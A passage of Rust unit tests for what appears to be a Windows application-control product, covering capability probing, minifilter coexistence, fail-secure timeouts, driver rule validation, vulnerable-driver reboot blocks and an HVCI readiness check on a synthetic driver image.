    let probe = RuntimeProbeInput {
        driver_present: false,
        driver_connected: false,
        native_ci_active: true,
        safe_mode: true,
        ..Default::default()
    };
    let cfg = CapabilityPolicyConfig {
        strategy: EnforcementStrategy::Layered,
        safe_mode_behaviour: SafeModeBehaviour::NativeOnly,
        ..Default::default()
    };
    let caps = compute_capabilities(&probe, &cfg, &[], vec![], 0);
    assert!(caps.pre_exec_exe_block.blocks_pre_execution());
    assert!(caps.alerts.contains(&CapabilityAlert::SafeModeBoot));
}

fn check_coexistence_unknown_higher_altitude() {
    let table = InteropTable::default();
    let products = table.classify_filters(&[FilterInstance {
        service_name: "RogueHighFilter".into(),
        altitude: "385000".into(),
        signer: None,
    }]);
    assert_eq!(products.len(), 1);
    assert!(products[0].potential_conflict);
}

fn check_abi_overlong_path_bounded() {
    let mut req = VerdictRequest::new(1, 100, AccessKind::ProcessImage);
    let huge = "A".repeat(MAX_ABI_PATH_BYTES + 1);
    assert!(!req.set_path(&huge));
}

fn check_fallback_fail_secure_timeout_denies() {
    let mut sm = FallbackStateMachine::new(CapabilityPolicyConfig {
        strategy: EnforcementStrategy::Layered,
        failure_mode: DriverFailureMode::FailSecure,
        timeout_alert_threshold: 1,
        ..Default::default()
    });
    let dec = sm.decide_on_failure(
        FallbackCondition::VerdictTimeout,
        &ImageTrustContext::default(),
        Timestamp::from_unix_micros(1_800_000_000_000_000).unwrap(),
    );
    assert_eq!(dec.action, VerdictAction::Deny);
    assert_eq!(dec.alert, Some(CapabilityAlert::VerdictTimeoutsHigh));
}

fn check_driver_hvci_and_filepath_policy_check() {
    // 1. FilePath-only rule on ObjectType::Driver is rejected (#105).
    let bad_rule = Rule {
        id: RuleId("019a0000-0000-7000-8000-000000000230".parse().unwrap()),
        display_id: None,
        name: "Path-only driver rule".into(),
        description: None,
        enabled: true,
        activates_at: None,
        expires_at: None,
        on_expire: Default::default(),
        object_types: vec![ObjectType::Driver],
        match_: Match::Criterion(Criterion::new(
            Field::PathFull,
            Operator::Wildcard,
            [r"C:\Windows\System32\drivers\*.sys"],
        )),
        catch_all: false,
        attribute: false,
        action: Action::Allow {},
        effects: Effects::default(),
        order: None,
        priority: None,
        enforcement_override: EnforcementOverride::Inherit,
        scope: None,
        metadata: RuleMetadata::default(),
    };
    assert!(validate_driver_rule(&bad_rule).is_some());

    // 2. Vulnerable loaded driver triggers pending_reboot_for_driver_block.
    let loaded_vuln = DriverInventoryItem {
        name: "vuln_test.sys".into(),
        image_path: r"C:\Windows\System32\drivers\vuln_test.sys".into(),
        sources: BTreeSet::from([DriverSource::LoadedModule]),
        sha256_hex: Some("cc".repeat(32)),
        authenticode_sha256_hex: None,
        page_hash_sha256_hex: None,
        signer: None,
        has_certification_eku: false,
        is_cross_signed: false,
        start_type: DriverStartType::Demand,
        load_order_group: None,
        altitude: None,
        is_boot_critical: false,
        hvci: None,
    };
    let pending = compute_pending_reboot_blocks(
        &[loaded_vuln],
        &BTreeSet::from(["cc".repeat(32)]),
        &BTreeSet::new(),
    );
    assert_eq!(pending.len(), 1);

    // 3. Static HVCI analyzer flags RWX + ExAllocatePool driver.
    let pe = PeInfo {
        file_size: 4096,
        e_lfanew: 0x80,
        coff: CoffHeader {
            offset: 0x84,
            machine: Machine::Amd64,
            number_of_sections: 1,
            time_date_stamp: 0,
            pointer_to_symbol_table: 0,
            number_of_symbols: 0,
            size_of_optional_header: 240,
            characteristics: FileCharacteristics(
                FileCharacteristics::EXECUTABLE_IMAGE | FileCharacteristics::SYSTEM,
            ),
        },
        optional: OptionalHeader {
            offset: 0x98,
            format: PeFormat::Pe32Plus,
            linker_version: (14, 0),
            size_of_code: 4096,
            size_of_initialized_data: 0,
            size_of_uninitialized_data: 0,
            entry_point: 0x1000,
            base_of_code: 0x1000,
            image_base: 0x1_4000_0000,
            section_alignment: 0x1000,
            file_alignment: 0x200,
            os_version: (10, 0),
            image_version: (1, 0),
            subsystem_version: (10, 0),
            win32_version_value: 0,
            size_of_image: 0x2000,
            size_of_headers: 0x400,
            checksum: 0,
            checksum_offset: 0,
            subsystem: Subsystem::Native,
            dll_characteristics: DllCharacteristics(0),
            size_of_stack_reserve: 0,
            size_of_stack_commit: 0,
            size_of_heap_reserve: 0,
            size_of_heap_commit: 0,
            loader_flags: 0,
            number_of_rva_and_sizes: 16,
        },
        data_directories: Vec::new(),
        sections: vec![Section {
            header_offset: 0,
            name: ".rwx".into(),
            raw_name: *b".rwx\0\0\0\0",
            virtual_size: 0x1000,
            virtual_address: 0x1000,
            size_of_raw_data: 0x200,
            pointer_to_raw_data: 0x400,
            characteristics: SectionCharacteristics(
                SectionCharacteristics::MEM_READ
                    | SectionCharacteristics::MEM_WRITE
                    | SectionCharacteristics::MEM_EXECUTE,
            ),
            entropy: None,
        }],
        checksum: Checksum {
            stored: 0,
            computed: None,
        },
        certificate_table: None,
        certificate_table_issue: None,
        overlay: None,
        debug: DebugInfo::default(),
        resources: None,
        version_info: None,
        imports: Some(ImportInfo {
            modules: vec![ImportedModule {
                name: "ntoskrnl.exe".into(),
                name_cut: false,
                name_lossy: false,
                functions: vec![ImportedFunction::Name {
                    name: "ExAllocatePool".into(),
                    hint: 0,
                }],
                function_count: 1,
            }],
            all_module_names: vec!["ntoskrnl.exe".into()],
            kernel_modules: vec!["ntoskrnl.exe"],
            function_count: 1,
            truncated: false,
        }),
        exports: None,
        manifest: None,
        manifest_id: None,
        driver: DriverClass {
            is_kernel_driver: true,
            signals: Vec::new(),
        },
        parse_warnings: Vec::new(),
        parse_warnings_truncated: false,
    };
    let report = analyze_hvci_readiness(&pe);
    assert!(!report.compatible);
    assert_eq!(report.rwx_sections, vec![".rwx"]);
    assert_eq!(
        report.dynamic_code_imports,
        vec!["ntoskrnl.exe!ExAllocatePool"]
    );
}
